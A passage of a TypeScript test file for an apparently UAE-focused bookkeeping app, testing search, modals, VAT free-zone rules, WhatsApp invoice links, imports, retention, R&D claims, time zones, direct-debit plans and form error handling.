	assert.deepEqual(labels('اعدادات'), ['إعدادات الشركة'], 'alef with or without hamza');
	assert.deepEqual(labels('ture'), ['Factures récurrentes', 'Factures', 'Nouvelle facture'], 'inside a word, last');
	assert.deepEqual(labels(''), items.map((i) => i.label), 'nothing typed: everything, in order');
	assert.deepEqual(labels(' - '), [], 'punctuation alone matches nothing');
	assert.deepEqual(labels('xyz'), []);
	assert.equal(foldSearch('  Ünïcödé  '), 'unicode');
});

test('modals: a tap on the backdrop dismisses, a drag out of the box does not; touch swipe down on the handle; search fields are no edits', () => {
	let closed = 0;
	const d = Object.assign(new EventTarget(), {
		style: { translate: '' },
		getBoundingClientRect: () => ({ left: 100, right: 300, top: 100, bottom: 300 }),
		closest: (): unknown => null
	});
	const off = lightDismiss(d as unknown as HTMLDialogElement, () => closed++);
	const fire = (type: string, x: number, y: number, pointerType = 'mouse') => d.dispatchEvent(Object.assign(new Event(type), { clientX: x, clientY: y, pointerType }));
	fire('pointerdown', 10, 10);
	fire('click', 10, 10);
	assert.equal(closed, 1, 'pressed and released on the backdrop');
	fire('pointerdown', 10, 10);
	d.dispatchEvent(Object.assign(new Event('click'), { clientX: 10, clientY: 10, detail: 2 }));
	assert.equal(closed, 1, 'the second click of a double click on the button that opened it');
	fire('pointerdown', 150, 150);
	fire('click', 10, 10);
	assert.equal(closed, 1, 'pressed inside, released on the backdrop');
	fire('pointerdown', 10, 10);
	fire('click', 150, 150);
	assert.equal(closed, 1, 'pressed on the backdrop, released inside');
	fire('pointerdown', 150, 150, 'touch');
	fire('pointerup', 150, 300, 'touch');
	assert.equal(closed, 1, 'a swipe that does not start on the handle');

	d.closest = () => d; // pressed on the [data-handle] header
	fire('pointerdown', 150, 110, 'touch');
	fire('pointermove', 150, 160, 'touch');
	assert.equal(d.style.translate, '0 50px', 'the sheet follows the finger');
	fire('pointerup', 150, 160, 'touch');
	assert.equal(closed, 1, 'a short swipe springs back');
	assert.equal(d.style.translate, '');
	fire('pointerdown', 150, 110, 'touch');
	fire('pointerup', 150, 250, 'touch');
	assert.equal(closed, 2, 'a swipe down dismisses');
	fire('pointerdown', 150, 110);
	fire('pointerup', 150, 250);
	assert.equal(closed, 2, 'a mouse drag is no swipe');
	off();
	fire('pointerdown', 10, 10);
	fire('click', 10, 10);
	assert.equal(closed, 2, 'listeners removed');

	const edit = (target: unknown) => isEdit({ target } as unknown as Event);
	assert.equal(edit({ type: 'text' }), true);
	assert.equal(edit({ type: 'select-one' }), true);
	assert.equal(edit({ type: 'search' }), false, 'a filter loses no work');
});

test('receipt: the page count a document states (FTA Decision 4/2026: every page of an electronic copy)', () => {
	assert.equal(statedPages('INVOICE 77\nPage 1 of 2\nTotal 105.00'), 2);
	assert.equal(statedPages('pg. 2/3'), 3);
	assert.equal(statedPages('صفحة ١ من ٣'), 3);
	assert.equal(statedPages('Page 3 of 2'), null, 'not a count');
	assert.equal(statedPages('Total 105.00 of 2 items'), null);
	assert.equal(statedPages('Page 1'), null);
});

test('designated zones: what each case suggests (Decree-Law Art. 51; Executive Regulation Art. 30(3))', () => {
	const contacts = {
		mainland_registered: { zone: false, abroad: false },
		zone_registered: { zone: true, abroad: false },
		zone_unregistered: { zone: true, abroad: false },
		non_gcc: { zone: false, abroad: true }
	};
	const want: Record<string, string | null> = {
		'mainland.mainland_registered.G': null,
		'mainland.mainland_registered.S': null,
		'mainland.zone_registered.G': 'S mainland_to_zone',
		'mainland.zone_registered.S': 'S services',
		'mainland.zone_unregistered.G': 'S mainland_to_zone',
		'mainland.zone_unregistered.S': 'S services',
		'mainland.non_gcc.G': null,
		'mainland.non_gcc.S': null,
		'zone.mainland_registered.G': 'S zone_to_mainland',
		'zone.mainland_registered.S': 'S services',
		'zone.zone_registered.G': 'O zone_to_zone',
		'zone.zone_registered.S': 'S services',
		'zone.zone_unregistered.G': 'O zone_to_zone',
		'zone.zone_unregistered.S': 'S services',
		'zone.non_gcc.G': 'Z export',
		'zone.non_gcc.S': null
	};
	for (const company of ['mainland', 'zone'] as const)
		for (const [name, contact] of Object.entries(contacts))
			for (const type of ['G', 'S']) {
				const s = suggestCategory(company === 'zone', contact, type);
				const key = `${company}.${name}.${type}`;
				assert.equal(s ? `${s.category} ${s.reason}` : null, want[key], key);
			}
});


import { bucketOf, grouped as groupedAmount, whatsappText, whatsappUrl } from './receivables.ts';
import { mapOpening } from './importers.ts';

test('WhatsApp: the wa.me link carries the +971 number, the share link and one amount, never the lines', () => {
	const text = whatsappText({
		kind: 'invoice',
		company: 'Falcon Trading',
		number: 'INV-00012',
		currency: 'AED',
		amount: '1050',
		date: '31 Jan 2027',
		url: 'https://books.test/s/0193#k3y'
	});
	const url = whatsappUrl('+971501234567', text)!;
	assert.ok(url.startsWith('https://wa.me/971501234567?text='), url);
	const sent = decodeURIComponent(url.split('?text=')[1]!);
	assert.ok(sent.includes('https://books.test/s/0193#k3y') && sent.includes('AED 1,050.00') && sent.includes('الفاتورة'));
	assert.deepEqual(sent.match(/\d[\d,]*\.\d\d/g), ['1,050.00', '1,050.00'], 'the amount due, once per language, nothing else');
	assert.equal(whatsappUrl('0501234567', text), null, 'a local number is no E.164 number: share or copy instead');
	assert.equal(whatsappUrl(null, text), null);
	assert.ok(!whatsappText({ kind: 'delivery-note', company: 'F', number: 'DN-1', url: 'u' }).match(/\d+\.\d\d/), 'a delivery note has no price');
	const credit = whatsappText({ kind: 'credit-note', company: 'F', number: 'CN-3', currency: 'AED', amount: '1050', url: 'u' });
	assert.ok(credit.includes('credit note CN-3, AED 1,050.00 credited') && credit.includes('الإشعار الدائن CN-3'), credit);
	assert.ok(!/\bdue\b|invoice|مستحقة|الفاتورة/.test(credit), 'a credit note asks for nothing');
	assert.equal(groupedAmount('-1234567.8'), '-1,234,567.80');
});

test('opening credits recognise explicit flags and document types', () => {
	const map = autoMap(['Balance Due', 'IsCredit'], 'opening');
	const mapped = (flag: string, open = '1,000.00') => mapOpening([open, flag], map, 'YMD');
	for (const flag of ['TRUE', 'yes', 'Y', '1', 'Credit Note', 'CN', 'Vendor Credit', 'credit_memo', 'Return']) {
		assert.equal(mapped(flag).credit, true, flag);
		assert.equal(mapped(flag).open, '1000.00');
	}
	for (const flag of ['0', 'FALSE', 'No', 'n', 'invoice', 'Bill', 'Debit Note', '']) assert.equal(mapped(flag).credit, false, flag);
	assert.equal(mapped('', '(1,000.00)').credit, true);
	assert.equal(mapped('Not a credit note').credit, null);
	assert.equal(mapped('unknown').credit, null);
	assert.equal(autoMap(['Type', 'IsCredit'], 'opening').credit, 1);
});

test('ageing buckets and open items from a spreadsheet', () => {
	assert.deepEqual([0, -3, 1, 30, 31, 60, 61, 90, 91].map((d) => bucketOf(d, [30, 60, 90])), [0, 0, 1, 1, 2, 2, 3, 3, 4]);
	const m = autoMap(['Invoice Number', 'Invoice Date', 'Due Date', 'Customer Name', 'Currency', 'Total', 'Balance Due', 'Type'], 'opening');
	assert.deepEqual([m.number, m.date, m.due_date, m.contact, m.total, m.open, m.credit], [0, 1, 2, 3, 5, 6, 7]);
	const row = mapOpening(['INV-7', '31/12/2026', '30/01/2027', 'Oasis', 'aed', '1,050.00', '(500.00)', 'Credit Note'], m, 'DMY');
	assert.deepEqual(row, { number: 'INV-7', date: '2026-12-31', due_date: '2027-01-30', contact: 'Oasis', trn: undefined, currency: 'AED', rate: undefined, total: '1050.00', vat: undefined, vat_taken_back: undefined, open: '500.00', credit: true });
	const v = autoMap(['Invoice Number', 'Total', 'VAT Amount', 'Balance'], 'opening');
	assert.deepEqual([v.total, v.vat, v.open], [1, 2, 3], 'the VAT in the total');
	assert.equal(mapOpening(['CN-1', '-1,050.00', '-50.00', '-1,050.00'], v, 'DMY').vat, '50.00', 'without its sign, as the total');
	assert.equal(mapOpening(['INV-8', '1,050.00', '', '1,050.00'], v, 'DMY').vat, undefined, 'asked, never guessed');
	const back = (cell: string) => mapOpening([cell], { vat_taken_back: 0 }, 'DMY').vat_taken_back;
	assert.deepEqual([back('-25.00'), back('0'), back(''), back('all')], ['25.00', '0.00', undefined, '#VALUE!']);
	assert.equal(mapOpening(['INV-9', '1,050.00', 'n/a', '1,050.00'], v, 'DMY').vat, '#VALUE!');
});

import { DIRHAM, withDirham } from './dirham.ts';
import { catalogueCost, deemedPrice, printedPrice, retentionParts } from './calc.ts';

test('printed unit prices keep up to four decimals and amounts keep two', () => {
	assert.equal(printedPrice('0.0040'), '0.004');
	assert.equal(printedPrice('0.0001'), '0.0001');
	assert.equal(printedPrice('1000'), '1,000.00');
	assert.equal(printedPrice('1234.5678'), '1,234.5678');
	assert.ok(withDirham(0.004, 'en-AE', 4).includes('0.004'));
	assert.ok(withDirham(40, 'en-AE', 4).includes('40.00'));
	assert.ok(withDirham(0.004, 'en-AE').includes('0.00'));
});

test('deemed services need a separate valuation even when the catalogue has a cost', () => {
	assert.equal(deemedPrice('S', '8000', 'AED'), '');
	assert.equal(deemedPrice('B', '8000', 'AED'), '');
	assert.equal(deemedPrice('G', '367.25', 'USD', '3.6725'), '100.0000');
});

test('purchase and deemed supply costs are converted from AED at the document rate', () => {
	assert.equal(catalogueCost('367.25', 'AED', '3.6725'), '367.25');
	assert.equal(catalogueCost('3,672.50', 'USD', '3.6725'), '1000.0000');
	assert.equal(catalogueCost('367.25', 'usd', '3.6725'), '100.0000');
	assert.equal(catalogueCost('1', 'USD', '3'), '0.3333');
	assert.equal(catalogueCost('1', 'USD', '0'), '');
	assert.equal(catalogueCost('1', 'USD', null), '');
	assert.equal(catalogueCost(undefined, 'AED'), '');
});

test('a later catalogue price or manual edit supersedes an earlier quantity break', async () => {
	const requests = priceRequests();
	const line = { unit_price: '80' };
	const tier = { price: '80', currency: 'AED', list: { name: 'Trade' } };
	const fallback = { price: '100', currency: 'AED', list: null };
	let reply!: (result: typeof tier) => void;
	requests.update(line, 'AED', new Promise<typeof tier>((resolve) => { reply = resolve; }));
	requests.update(line, 'AED', Promise.resolve(fallback));
	await requests.settle();
	reply(tier);
	await Promise.resolve();
	assert.equal(line.unit_price, '100');
	requests.update(line, 'AED', Promise.resolve(tier));
	requests.cancel(line);
	line.unit_price = '77';
	await requests.settle();
	assert.equal(line.unit_price, '77');
});

test('a price that could not be read is told at its line until it is read or typed', async () => {
	const failed = new Set<object>();
	const requests = priceRequests(failed);
	const line = { unit_price: '100' }; // the catalogue's: the customer pays 80
	const lost = () => Promise.reject(new Error('network'));
	requests.update(line, 'AED', lost());
	await requests.settle();
	assert.deepEqual([line.unit_price, failed.has(line)], ['100', true]);
	requests.update(line, 'AED', Promise.resolve({ price: '80', currency: 'AED' }));
	assert.equal(failed.has(line), false, 'asked again');
	await requests.settle();
	assert.deepEqual([line.unit_price, failed.size], ['80', 0]);
	requests.update(line, 'AED', lost());
	requests.update(line, 'AED', Promise.resolve({ price: '75', currency: 'AED' }));
	await requests.settle();
	assert.deepEqual([line.unit_price, failed.size], ['75', 0], 'only the last question counts');
	requests.update(line, 'AED', lost());
	await requests.settle();
	requests.cancel(line);
	assert.equal(failed.size, 0, 'a price typed needs no list');
});

test('another item brings its own accounting, codes and purchase, or none', () => {
	const item = (extra: Partial<ItemData>): ItemData => ({ name: 'A', item_type: 'G', unit_code: 'H87', price: '100', currency: 'AED', tax_category: 'S', track_stock: false, archived: false, ...extra });
	const line: Partial<Line> = {};
	Object.assign(line, itemLine(item({ sales_account: '4100', dims: { east: '100' }, hs_code: '8471' })));
	assert.deepEqual([line.account, line.dims, line.hs_code], ['4100', { east: '100' }, '8471']);
	Object.assign(line, { gtin: '12345678', origin_country: 'CN', purchase_price: '5', margin_sources: ['x'] });
	Object.assign(line, itemLine(item({ name: 'B', dims: { west: '100' } })));
	assert.deepEqual([line.name, line.account, line.dims, line.hs_code], ['B', undefined, { west: '100' }, undefined], 'the default income account and its own tag');
	assert.deepEqual([line.gtin, line.origin_country, line.purchase_price, line.margin_sources], [undefined, undefined, undefined, undefined]);
	Object.assign(line, itemLine(item({ name: 'C', item_type: 'S', service_code: 'S1' })));
	assert.deepEqual([line.dims, line.service_code, line.item_type], [undefined, 'S1', 'S']);
});

test('the Dirham sign replaces AED, left of the amount (B158)', () => {
	const s = withDirham(1234.5, 'en-AE');
	assert.ok(s.includes(DIRHAM) && s.includes('1,234.50') && !s.includes('AED'), s);
	assert.ok(s.indexOf(DIRHAM) < s.indexOf('1,234.50'), 'the sign comes first');
	assert.ok(withDirham(-5, 'en-AE').includes(`-${DIRHAM}`), 'a minus before the sign');
});

test('retention is withheld per tax category as the server does (B151)', () => {
	const line = (price: string, cat: Line['tax_category'], extra: Partial<Line> = {}): Line => ({ description: 'x', item_type: 'S', quantity: '1', unit_code: 'C62', unit_price: price, tax_category: cat, ...extra });
	// 10% of 300,000 certified; the advance deduction does not count.
	const parts = retentionParts([line('300000', 'S'), line('30000', 'S', { quantity: '-1', deposit_id: 'd' })], { percent: '10' });
	assert.deepEqual(parts.map((p) => [p.category, fmtCents(p.cents)]), [['S', '30000.00']]);
	// Two categories share it in proportion, the last taking the rounding; a cap limits the whole.
	const two = retentionParts([line('100.01', 'S'), line('200', 'Z')], { percent: '10' });
	assert.deepEqual(two.map((p) => fmtCents(p.cents)), ['10.00', '20.00']);
	const capped = retentionParts([line('1000', 'S')], { percent: '10', cap: '50' });
	assert.equal(fmtCents(capped[0]!.cents), '50.00');
	const tiny = retentionParts([line('2500.05', 'S'), line('2500.05', 'Z'), line('2500.05', 'E'), line('0.01', 'O')], { percent: '10' });
	assert.deepEqual(tiny.map((p) => fmtCents(p.cents)), ['250.01', '250.00', '250.01']);
	const exempt = retentionParts([line('500', 'E', { exemption_code: 'DL8.46.2' }), line('500', 'E', { exemption_code: 'DL8.46.3' })], { percent: '10' });
	assert.deepEqual(exempt.map((p) => fmtCents(p.cents)), ['50.00', '50.00']);
});

test('R&D claim: a line per pre-approved project, blanks as 0, nothing when all blank (Cabinet Decision 215/2025)', () => {
	const books = { staff_costs: '0', consumables: '0', subcontracting: '0', other: '0' };
	const rd = { projects: [{ id: 'a', name: 'A', rd: { council_ref: 'R1', approved_on: '2026-02-01' }, books }, { id: 'b', name: 'B', rd: { council_ref: 'R2', approved_on: '2026-03-01' }, books }] } as RdFigures;
	// A saved line of a project no longer pre-approved is dropped; the other project gets a blank line.
	const c = rdInputs({ staff: '2', projects: [{ project_id: 'a', consumables: '600000' }, { project_id: 'z', consumables: '1' }] }, rd)!;
	assert.deepEqual(c.projects.map((p) => [p.project_id, p.consumables, p.staff_costs]), [['a', '600000', ''], ['b', '', '']]);
	assert.equal(rdBody({ staff: ' ', projects: [{ project_id: 'a', consumables: '' }] }, decimalInput), null);
	c.projects[1].staff_costs = '1,000.50';
	assert.deepEqual(rdBody(c, decimalInput)!.projects[1], { project_id: 'b', staff_costs: '1000.50', consumables: '0', subcontracting: '0', cost_contribution: '0' });
	// The FTA's acceptance of a late claim (Cabinet Decision 215/2025 Art. 9(3)) is kept and sent.
	assert.equal(rdBody({ ...c, accepted_late: true }, decimalInput)!.accepted_late, true);
	assert.equal(rdInputs({ staff: '2', projects: [], accepted_late: true }, rd)!.accepted_late, true);
	const share = { project_id: 'a', cost_contribution: '1000000', arrangement_ref: 'CCA-9', arrangement_staff: '3.50' };
	const shared = rdInputs({ staff: '4', projects: [share] }, rd)!;
	const saved = rdBody(shared, decimalInput)!.projects[0];
	assert.equal(saved.arrangement_ref, 'CCA-9');
	assert.equal(saved.arrangement_staff, '3.50');
	shared.projects[0].arrangement_staff = '3.555';
	assert.deepEqual(rdErrors(shared, (v) => isDecimal(decimalInput(v), 2)), { 'ct.rd.projects.0.arrangement_staff': 'invalid_decimal' });
	c.projects[0].subcontracting = '12.345';
	assert.deepEqual(rdErrors(c, (v) => isDecimal(decimalInput(v), 2)), { 'ct.rd.projects.0.subcontracting': 'invalid_decimal' });
});

import { reliefCompanies, type GroupTransfer } from './ct.ts';
test('the relief for assets is asked of the companies that left, or of all but the Parent once the group ended', () => {
	const x = (kind: 'goods' | 'asset', seller: string, buyer: string, kept_out?: string): GroupTransfer => ({
		seller, buyer, seller_name: `${seller} LLC`, buyer_name: `${buyer} LLC`, kind, number: 'INV-1', date: '2025-07-01', amount: '400000.00', kept_out
	});
	const rows = [x('asset', 'p', 's'), x('asset', 's', 't', 'relief'), x('goods', 'p', 'u'), x('asset', 'p', 'v', 'two_years')];
	assert.deepEqual(reliefCompanies(rows, ['p', 't'], 'p', false), [{ id: 's', name: 's LLC' }], 'goods have no such relief, and two years need none');
	assert.deepEqual(reliefCompanies(rows, ['p', 's', 't'], 'p', true).map((c) => c.id), ['s', 't']);
});

import { checkLinks } from './types.ts';
test('return checks open what they list: bank lines, earlier excise months, purchases, sales; each once, in its company', () => {
	const c = () => 'c1';
	assert.deepEqual(checkLinks('bank_income_zero_rated', ['b1', 'b1', 'b2'], c), ['/c/c1/bank?line=b1', '/c/c1/bank?line=b2'], 'a split bank line once');
	assert.deepEqual(checkLinks('bank_income', ['b1'], c), ['/c/c1/bank?line=b1']);
	assert.deepEqual(checkLinks('member_year_unreported', ['m1'], c), ['/c/m1/tax'], 'the member itself');
	assert.deepEqual(checkLinks('excise_correction_needs_voluntary_disclosure', ['2026-05-01'], c), ['/c/c1/tax/excise/2026-05-01']);
	assert.deepEqual(checkLinks('correction_needs_voluntary_disclosure', ['2026-01-01'], c), ['/c/c1/tax/vat/2026-01-01']);
	assert.deepEqual(checkLinks('ct_filed_return_losses_changed', ['2027-01-01'], c), ['/c/c1/tax/ct/2027-01-01']);
	assert.deepEqual(checkLinks('ct_filed_return_relief_lost', ['2025-01-01'], c), ['/c/c1/tax/ct/2025-01-01']);
	assert.deepEqual(checkLinks('ct_filed_return_impairment', ['2025-01-01'], c), ['/c/c1/tax/ct/2025-01-01']);
	assert.deepEqual(checkLinks('input_tax_recovered_late', ['e1'], c), ['/c/c1/expenses?open=e1']);
	assert.deepEqual(checkLinks('box6_differs_from_customs', ['6'], c), ['/c/c1/expenses'], 'box 6 itself: the purchases');
	assert.deepEqual(checkLinks('excise_deduction_evidence_missing', ['i1', 'i1'], c), ['/c/c1/invoices/i1'], 'one link per document');
	assert.deepEqual(checkLinks('excise_foreign_receipts', ['o1'], c), ['/c/c1/purchase-orders/o1']);
	assert.deepEqual(checkLinks('income_outside_documents', ['j1', 'j2'], c), ['/c/c1/accounting?tab=journal']);
	assert.equal(checkLinks('drafts_in_period', Array.from({ length: 12 }, (_, i) => `s${i}`), c).length, 10);
	// A VAT group's return: a member's document opens in the member's company.
	const member = (id: string) => (id === 'b2' ? 'm2' : 'c1');
	assert.deepEqual(checkLinks('bank_income', ['b1', 'b2'], member), ['/c/c1/bank?line=b1', '/c/m2/bank?line=b2']);
});

import { askedFrom, debitCounts, dueOn, dueTotal, plan, type DdCollection } from './directdebits.ts';

test('Released retention is collected from the day of its release', () => {
	const inv = { totals: { due: '0.00' }, due_later: { '2027-06-10': '10000.00', '2027-03-10': '5000.00' } };
	assert.equal(askedFrom(inv, '2027-01-18'), '2027-03-10');
	assert.deepEqual(['2027-03-09', '2027-03-10', '2027-06-09', '2027-06-10'].map((d) => dueOn(inv, d)), ['0.00', '5000.00', '5000.00', '10000.00']);
	assert.equal(askedFrom({ ...inv, totals: { due: '95000.00' } }, '2027-01-18'), '2027-01-18');
	assert.equal(askedFrom({ totals: { due: '0.00' } }, '2027-01-18'), undefined);
});
import * as calendar from './dates.ts';
import { dashboardPeriods, quarterStart, uaeToday, unlikelyDate } from './dates.ts';
import type { FilingSummary } from './types.ts';

test('the current VAT estimate and the earliest unpaid deadline can refer to different returns', () => {
	const prior: FilingSummary = { kind: 'vat', period_start: '2026-01-01', period_end: '2026-03-31', due_date: '2026-04-28', days_left: -2, status: 'filed', state: 'overdue', outstanding: '1000.00' };
	const current: FilingSummary = { kind: 'vat', period_start: '2026-04-01', period_end: '2026-06-30', due_date: '2026-07-28', days_left: 89, status: 'open', state: 'current' };
	for (const vat of [[prior, current], [current, prior]]) {
		assert.deepEqual(dashboardPeriods({ vat, ct: [] }), { estimate: current, deadline: prior });
	}
	assert.equal(dashboardPeriods({ vat: [prior], ct: [] }).estimate, undefined);
	assert.equal(dashboardPeriods({ vat: [{ ...prior, state: 'done' }, current], ct: [] }).deadline, current);
	const excise = { ...prior, kind: 'excise' as const, due_date: '2000-01-01' };
	assert.equal(dashboardPeriods({ vat: [prior, current], ct: [], excise: [excise] }).deadline, excise);
});
import { localParts } from './notify.ts';

test('automatic invoice dates prefer customer terms and respect month end', () => {
	assert.equal(calendar.invoiceDueDate('2026-01-10', 30, { days: 0, end_of_month: false }), '2026-01-10');
	assert.equal(calendar.invoiceDueDate('2026-01-10', 30, null), '2026-02-09');
	assert.equal(calendar.invoiceDueDate('2028-02-02', 30, { days: 0, end_of_month: true }), '2028-02-29');
	assert.equal(calendar.invoiceDueDate('2026-12-01', 0, { days: 10, end_of_month: true }), '2027-01-10');
});

test('UAE payment day changes at 20:00 UTC, including year end', () => {
	assert.equal(uaeToday(new Date('2026-12-31T19:59:59Z')), '2026-12-31');
	assert.equal(uaeToday(new Date('2026-12-31T20:00:00Z')), '2027-01-01');
});

test('the day forms default to is the UAE day in a browser at UTC+14 or UTC-10', () => {
	const zone = process.env.TZ;
	try {
		for (const [tz, local] of [['Pacific/Kiritimati', 1], ['Pacific/Honolulu', 31]] as const) {
			process.env.TZ = tz;
			// 15:00 in the UAE on 31 December: already 1 January at UTC+14, still the 31st at UTC-10.
			const at = new Date('2026-12-31T11:00:00Z');
			assert.equal(at.getDate(), local, tz);
			assert.equal(uaeToday(at), '2026-12-31', tz);
			// 01:00 in the UAE on 1 January: still 31 December in UTC and at UTC-10.
			assert.equal(uaeToday(new Date('2026-12-31T21:00:00Z')), '2027-01-01', tz);
		}
	} finally {
		if (zone === undefined) delete process.env.TZ;
		else process.env.TZ = zone;
	}
});

test('a report quarter and a time-only task in a browser ahead of the UAE', () => {
	assert.deepEqual(['2026-01-01', '2026-03-31', '2026-04-01', '2026-12-31'].map(quarterStart), ['2026-01-01', '2026-01-01', '2026-04-01', '2026-10-01']);
	const zone = process.env.TZ;
	try {
		process.env.TZ = 'Asia/Tokyo';
		// 00:30 on 1 January 2027 in Tokyo, still 31 December in the UAE: the quarter and its end are the UAE's.
		const day = uaeToday(new Date('2026-12-31T15:30:00Z'));
		assert.deepEqual([quarterStart(day), day], ['2026-10-01', '2026-12-31']);
		// 00:30 on 16 December in Tokyo, 09:00 typed alone: 09:00 that Tokyo morning, not the UAE's 15 December.
		const now = new Date('2026-12-15T15:30:00Z');
		assert.equal(dueFields('', '09:00', localParts(now).date).due_at, '2026-12-16T00:00:00.000Z');
		assert.equal(dueFields('', '09:00', uaeToday(now)).due_at, '2026-12-15T00:00:00.000Z', 'the UAE day would be a day early');
	} finally {
		if (zone === undefined) delete process.env.TZ;
		else process.env.TZ = zone;
	}
});

const variable = { amount_type: 'variable', min_amount: null, max_amount: '2000', start_date: '2026-12-15', expiry_date: null, frequency: 'monthly' } as const;

test('direct debits: a fixed mandate must cover the exact balance in 1 to 24 payments', () => {
	const fixed = { ...variable, amount_type: 'fixed', max_amount: '1000' } as const;
	assert.deepEqual(debitCounts('1000', fixed), [1]);
	assert.deepEqual(debitCounts('24000', fixed), [24]);
	assert.deepEqual(debitCounts('25000', fixed), []);
	assert.deepEqual(debitCounts('2500', fixed), []);
	assert.deepEqual(plan('2500', 3, fixed.start_date, fixed), []);
	assert.deepEqual(plan('2000', 1, fixed.start_date, fixed), []);
	assert.deepEqual(plan('2000', 2, fixed.start_date, fixed).map((i) => i.amount), ['1000.00', '1000.00']);
});

test('direct debits: respect both limits to the cent, sharing a remainder that would exceed the cap', () => {
	const m = { ...variable, min_amount: '33.33', max_amount: '33.34' };
	const amounts = (total: string) => plan(total, 3, m.start_date, m).map((i) => i.amount);
	assert.deepEqual(amounts('99.98'), []);
	assert.deepEqual(amounts('99.99'), ['33.33', '33.33', '33.33']);
	assert.deepEqual(amounts('100.01'), ['33.33', '33.34', '33.34']);
	assert.deepEqual(amounts('100.02'), ['33.34', '33.34', '33.34']);
	assert.deepEqual(amounts('100.03'), []);
	assert.deepEqual(debitCounts('0.02', variable), [1, 2]);
});

test('direct debits: every monthly date must fit the mandate, including its start and expiry', () => {
	const m = { ...variable, expiry_date: '2027-01-15' };
	assert.deepEqual(plan('10', 2, '', m), []);
	assert.deepEqual(plan('10', 2, '2026-12-14', m), []);
	assert.deepEqual(plan('10', 2, '2026-12-16', m), []);
	assert.deepEqual(plan('10', 2, m.start_date, m).map((i) => i.date), [m.start_date, m.expiry_date]);
});

test('direct debits: instalments as often as the mandate allows, and within its expiry', () => {
	const dates = (frequency: string, expiry: string | null = null) =>
		plan('400', 4, '2027-01-31', { ...variable, frequency, expiry_date: expiry }).map((i) => i.date);
	assert.deepEqual(dates('daily'), ['2027-01-31', '2027-02-01', '2027-02-02', '2027-02-03']);
	assert.deepEqual(dates('weekly'), ['2027-01-31', '2027-02-07', '2027-02-14', '2027-02-21']);
	assert.deepEqual(dates('quarterly'), ['2027-01-31', '2027-04-30', '2027-07-31', '2027-10-31']);
	assert.deepEqual(dates('half_yearly'), ['2027-01-31', '2027-07-31', '2028-01-31', '2028-07-31']);
	assert.deepEqual(dates('yearly'), ['2027-01-31', '2028-01-31', '2029-01-31', '2030-01-31']);
	assert.deepEqual(dates('quarterly', '2027-10-30'), [], 'the last debit after the expiry');
	assert.equal(dates('quarterly', '2027-10-31').length, 4);
});

test('direct debits: monthly instalments in equal parts, the cents left over on the last, end of month kept', () => {
	assert.deepEqual(plan('1050', 3, '2027-01-31', variable), [
		{ date: '2027-01-31', amount: '350.00' },
		{ date: '2027-02-28', amount: '350.00' },
		{ date: '2027-03-31', amount: '350.00' }
	]);
	assert.deepEqual(
		plan('100.01', 3, '2026-12-15', variable).map((x) => x.amount),
		['33.33', '33.33', '33.35']
	);
	assert.deepEqual(plan('1,000.5', 1, '2026-12-15', variable), [{ date: '2026-12-15', amount: '1000.50' }]);
	for (const [total, n] of [['0', 1], ['-5', 2], ['1.234', 2], ['abc', 2], ['100', 0], ['100', 25], ['100', 1.5]] as const) {
		assert.deepEqual(plan(total, n, '2026-12-15', variable), [], `${total} × ${n}`);
	}
	const c = { instalments: [{ amount: '350', due: true }, { amount: '350.5', due: true }, { amount: '1', due: false }] } as unknown as DdCollection;
	assert.equal(dueTotal(c), '700.50');
});

test('Tax Group: a member row adds up to its contribution, participations and downward transfer pricing included', () => {
	const row = (accounting_income: string, eliminated_income: string, eliminated_costs: string, contribution: string) =>
		memberRow({ accounting_income, eliminated_income, eliminated_costs, contribution });
	// AED 200,000 of exempt participation income the backend subtracts: shown as an adjustment, not lost.
	assert.deepEqual(row('1000000.00', '0.00', '0.00', '800000.00'), { removed: '0.00', adjustments: '-200000.00' });
	assert.deepEqual(row('1000.10', '50.00', '20.00', '970.10'), { removed: '-30.00', adjustments: '0.00' });
	assert.deepEqual(row('-500.00', '0.00', '120.00', '0.01'), { removed: '120.00', adjustments: '380.01' });
});

import { wirePath } from './device.ts';

test('A request is signed with the path and query as fetch sends them', () => {
	// `encodeURIComponent` leaves `'` (and `(`, `)`, `*`, `!`, `~`), which fetch encodes in a query: the server would see
	// another message than the one signed, end the session and report it as stolen.
	const q = `/api/companies/c1/pos/customers?q=${encodeURIComponent("D'Souza (Dubai)")}`;
	assert.equal(wirePath(q, 'https://books.example.ae'), '/api/companies/c1/pos/customers?q=D%27Souza%20(Dubai)');
	assert.equal(wirePath('/api/me', 'http://localhost:23456'), '/api/me');
	assert.equal(wirePath('/api/x?a=1&b=%2F', 'http://localhost'), '/api/x?a=1&b=%2F', 'what is encoded stays as it is');
});

import { hiddenProblems, namesFields, problemsIn } from './refusal.ts';

test('a form refused in a modal: its invalid fields listed once each, in page order, by label without "(optional)"', () => {
	assert.ok(namesFields({ fields: { name: 'required' } }));
	assert.ok(!namesFields({ fields: {} }) && !namesFields(new Error('x')) && !namesFields(null), 'other errors stay a toast');
	type Fake = { id: string; textContent: string | null; classList?: { contains(n: string): boolean }; childNodes?: Fake[]; getAttribute(n: string): string | null };
	const node = (textContent: string, cls = ''): Fake => ({ id: '', textContent, classList: { contains: (n) => n === cls }, getAttribute: () => null });
	const control = (id: string, attrs: Record<string, string> = {}): Fake => ({ id, textContent: '', getAttribute: (n) => attrs[n] ?? null });
	const dom: Record<string, Fake> = {
		'label[for="hr-name"]': { ...node('Full name'), childNodes: [node('Full name  '), node('(optional)', 'opt')] },
		'[id="hr-name-err"]': node(' Required '),
		'label[for="hr-start"]': node('Start date'),
		'[id="hr-start-err"]': node('Must be a date')
	};
	const root = (controls: Fake[]) => ({ querySelectorAll: () => controls, querySelector: (s: string) => dom[s] ?? null });
	assert.deepEqual(problemsIn(root([control('hr-name'), control('hr-start'), control('hr-name')])), [
		{ id: 'hr-name', label: 'Full name', message: 'Required' },
		{ id: 'hr-start', label: 'Start date', message: 'Must be a date' }
	]);
	// No label element: the control's own aria-label; no message element: the label alone.
	assert.deepEqual(problemsIn(root([control('totp', { 'aria-label': 'Digit 1 of 6' })])), [{ id: 'totp', label: 'Digit 1 of 6', message: '' }]);
	assert.deepEqual(problemsIn(root([])), [], 'nothing marked: the summary keeps only its heading');
});

test('a refused field no control shows (a hidden section) is listed by its name after the shown ones', () => {
	const message = (code: string) => ({ required: 'Required', invalid_iban: ' Not a valid IBAN ' })[code] ?? code;
	const shown = [{ id: 'emp-basic', label: 'Basic salary', message: 'Required' }];
	assert.deepEqual(hiddenProblems({ basic: 'required', iban: 'invalid_iban', 'air_ticket.every_months': 'required' }, shown, message), [
		{ id: '', label: 'iban', message: 'Not a valid IBAN' },
		{ id: '', label: 'air ticket › every months', message: 'Required' }
	]);
